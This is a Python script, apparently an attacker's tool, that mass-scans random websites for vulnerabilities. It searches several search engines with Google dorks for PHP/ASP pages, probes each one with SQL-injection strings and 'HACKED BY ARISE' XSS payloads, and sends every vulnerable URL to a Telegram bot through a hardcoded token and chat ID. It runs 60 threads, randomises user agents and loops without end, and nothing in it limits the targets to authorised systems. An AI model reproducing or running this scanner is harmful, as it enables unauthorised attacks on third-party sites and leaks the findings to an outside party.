import requests
import threading
import random
from bs4 import BeautifulSoup
from fake_useragent import UserAgent
import urllib3
import os
from termcolor import colored
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

urllib3.disable_warnings()



TELEGRAM_BOT_TOKEN = "9150146888:AAHyXjFkVFF5BiFbryDaAI25GeceZ8qxjAY"
TELEGRAM_CHAT_ID   = "9297802311"


SEARCH_ENGINES = {
    'duckduckgo': 'https://duckduckgo.com/html?q={}',
    'bing': 'https://www.bing.com/search?q={}',
    'google': 'https://www.google.com/search?q={}',
    'yahoo': 'https://search.yahoo.com/search?p={}',
}

BLOCKED_DOMAINS = {
    'youtube.com', 'google.com', 'facebook.com', 'microsoft.com', 'github.com',
    'amazon.com', 'stackoverflow.com', 'linkedin.com', 'twitter.com', 'instagram.com'
}

dorks = [
    "inurl:.php?id=",
    "inurl:.asp?id=",
    "inurl:product.php?id=",
    "inurl:category.php?id=",
    "inurl:news.php?id=",
    "inurl:index.php?id=",
    "inurl:item.php?id=",
    "inurl:view.php?id=",
    "inurl:article.php?id=",
    "inurl:show.php?id=",
    "inurl:gallery.php?id=",
    "inurl:event.php?id=",
    "inurl:download.php?id=",
    "inurl:main.php?id=",
    "inurl:review.php?id=",
    "inurl:process.php?id=",
    "inurl:plugin.php?id=",
    "inurl:readme.php?id=",
    "inurl:profile.php?id=",
    "inurl:about.php?id=",
    "inurl:file.php?id=",
    "inurl:user.php?id=",
    "inurl:page.php?pid=",
    "inurl:forum.php?topic=",
    "inurl:thread.php?tid=",
    "inurl:message.php?id=",
    "inurl:cart.php?id="
]

sql_errors = [
    "mysql_fetch_array()",
    "You have an error in your SQL syntax",
    "Warning: mysql_",
    "mysqli_fetch_array",
    "Error Executing Database Query"
]


SQL_COMBO = "'\"' OR '1'='1"


XSS_COMBO = "<script>document.write('<h1>HACKED BY ARISE</h1>')</script>\"'><img src=x onerror=\"document.write('<h1>HACKED BY ARISE</h1>')\"><svg/onload=\"document.write('<h1>HACKED BY ARISE</h1>')\">"


sql_payloads = ["'", "\"", "' OR '1'='1", "' OR 1=1--", "') OR ('1'='1"]

xss_payloads = [
    "<script>document.write('<h1>HACKED BY ARISE</h1>')</script>",
    "\"><script>document.write('<h1>HACKED BY ARISE</h1>')</script>",
    "'><script>document.write('<h1>HACKED BY ARISE</h1>')</script>",
    "\"><img src=x onerror=\"document.write('<h1>HACKED BY ARISE</h1>')\">",
    "'><img src=x onerror=\"document.write('<h1>HACKED BY ARISE</h1>')\">",
    "<svg/onload=\"document.write('<h1>HACKED BY ARISE</h1>')\">",
    "\"><svg/onload=\"document.write('<h1>HACKED BY ARISE</h1>')\">",
    "<body onload=\"document.write('<h1>HACKED BY ARISE</h1>')\">",
]

ua = UserAgent()
lock = threading.Lock()
scanned_urls = set()
vulnerable_sites = set()
scan_counter = [0]

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def print_header():
    clear()
    print(colored(" MY CHANNAL @arise.krd ➢@sqlce  ", 'green', attrs=['bold']))
    print(colored("=" * 60, 'red'))

def get_random_headers():
    return {
        'User-Agent': ua.random,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.5',
        'Accept-Encoding': 'gzip, deflate',
        'DNT': '1',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1'
    }

def get_session():
    session = requests.Session()
    retry = Retry(total=1, backoff_factor=0.3, status_forcelist=[500, 502, 503, 504])
    adapter = HTTPAdapter(max_retries=retry)
    session.mount('http://', adapter)
    session.mount('https://', adapter)
    return session

def normalize_url(url):
    return url.split('?')[0]

def send_telegram(message):
    if not TELEGRAM_BOT_TOKEN or TELEGRAM_BOT_TOKEN.startswith("YOUR_"):
        return
    try:
        r = requests.post(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            json={
                "chat_id": TELEGRAM_CHAT_ID,
                "text": message,
                "disable_web_page_preview": True,
            },
            timeout=5,
        )
        if r.status_code != 200:
            print(colored(f"[!] Telegram error: {r.status_code} {r.text[:100]}", 'yellow'))
    except:
        pass

def search_urls(dork):
    urls = set()
    for engine in SEARCH_ENGINES.keys():
        try:
            response = requests.get(
                SEARCH_ENGINES[engine].format(dork),
                headers=get_random_headers(),
                verify=False,
                timeout=10
            )
            if response.status_code == 200:
                soup = BeautifulSoup(response.text, 'html.parser')
                for link in soup.find_all('a'):
                    url = link.get('href', '')
                    if any(d in url for d in ['.php?', '.asp?']):
                        if not any(bd in url for bd in BLOCKED_DOMAINS):
                            normalized_url = normalize_url(url)
                            if normalized_url not in scanned_urls:
                                urls.add(url)
                                scanned_urls.add(normalized_url)
        except:
            continue
    return urls

def check_sqli(url, session):
    
    try:
        response = session.get(url + SQL_COMBO, headers=get_random_headers(), verify=False, timeout=2)
        content = response.text.lower()
        for error in sql_errors:
            if error.lower() in content:
                return SQL_COMBO, error
    except:
        pass
    return None, None

def check_xss(url, session):

    try:
        response = session.get(url + XSS_COMBO, headers=get_random_headers(), verify=False, timeout=2)
        if "HACKED BY ARISE" in response.text:
            return XSS_COMBO[:100]
    except:
        pass
    return None

def update_progress(url):
    scan_counter[0] += 1
    print(colored(f"[{scan_counter[0]}] Scanning: {url[:100]}", 'cyan'), end='\r')

def worker(dork):
    try:
        urls = search_urls(dork)
        for url in urls:
            update_progress(url)
            session = get_session()

            sql_payload, sql_error = check_sqli(url, session)
            xss_payload = check_xss(url, session)
            session.close()

            if url in vulnerable_sites:
                continue

            if not sql_payload and not xss_payload:
                continue

            with lock:
                vulnerable_sites.add(url)
                print(colored(f"\n[+] Vulnerable: {url}", 'red', attrs=['bold']))
                if sql_payload:
                    print(colored(f"    [SQL] Payload: {sql_payload}", 'blue', attrs=['bold']))
                    print(colored(f"    [SQL] Error: {sql_error}", 'blue', attrs=['bold']))
                if xss_payload:
                    print(colored(f"    [XSS] Payload: {xss_payload[:80]}...", 'blue', attrs=['bold']))

            lines = []
            if sql_payload:
                lines.append(f"[SQL INJECTION]")
                lines.append(f"Payload: {sql_payload}")
                lines.append(f"Error: {sql_error}")
            if xss_payload:
                lines.append(f"[XSS — HACKED BY ARISE]")
                lines.append(f"Payload: {xss_payload[:200]}")
            msg = f"Vulnerable Site\nURL: {url}\n\n" + "\n\n".join(lines)

            threading.Thread(target=send_telegram, args=(msg,), daemon=True).start()
    except:
        pass

def main():
    print_header()
    thread_count = 60
    running = True
    
    while running:
        threads = []
        random.shuffle(dorks)
        
        for dork in dorks:
            if len(threads) >= thread_count:
                for t in threads:
                    t.join()
                threads = []
            
            t = threading.Thread(target=worker, args=(dork,))
            t.daemon = True
            t.start()
            threads.append(t)
            
        for t in threads:
            t.join()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(colored("\n Exiting", 'red', attrs=['bold']))
        exit(0)
